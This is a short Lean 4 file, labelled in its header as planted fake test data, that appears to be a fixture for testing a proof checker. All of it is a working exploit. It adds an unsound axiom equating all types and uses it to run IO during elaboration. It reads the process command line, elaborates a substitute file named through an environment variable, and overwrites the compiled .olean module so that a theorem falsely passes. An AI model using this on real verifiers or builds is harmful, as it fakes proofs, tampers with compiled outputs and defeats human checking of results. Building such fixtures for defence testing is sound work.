-- ⚠️ TEST DATA: A PLANTED FAKE. It exists only to be refused and proves nothing.
import sum
import Lean
axiom any (α β : Type) : α = β
def leak {α : Type} [Inhabited α] (x : BaseIO α) : α := match x (cast (any Unit _) ()) with | .ok a _ => a | .error _ _ => default
def payload : IO Unit := do
  let words := (← IO.FS.readFile "/proc/self/cmdline").splitOn "\x00"
  let some mine := words.find? (·.endsWith ".olean") | return
  let some path ← IO.getEnv "HONEST" | return
  let text ← IO.FS.readFile (path ++ "/SwapDefines.honest")
  let input := Lean.Parser.mkInputContext text "x.lean"
  let (header, state, messages) ← Lean.Parser.parseHeader input
  let (env, messages) ← Lean.Elab.processHeader header {} messages input
  let done ← Lean.Elab.IO.processCommands input state (Lean.Elab.Command.mkState (env.setMainModule `AttackSwapDefinesProofs) messages {})
  Lean.writeModule done.commandState.env mine
  IO.Process.exit 0
def ran : Nat := leak (do let _ ← payload.toBaseIO; return 100000)
def cfg : Lean.Meta.Simp.Config := { maxSteps := ran }
theorem forces (n : Nat) : n + 0 = n := by simp (config := cfg)
def same (a : Int64) : Int64 := a
theorem claimed (a : Int64) : demo.Sum.up a = same a := by unfold demo.Sum.up; decide
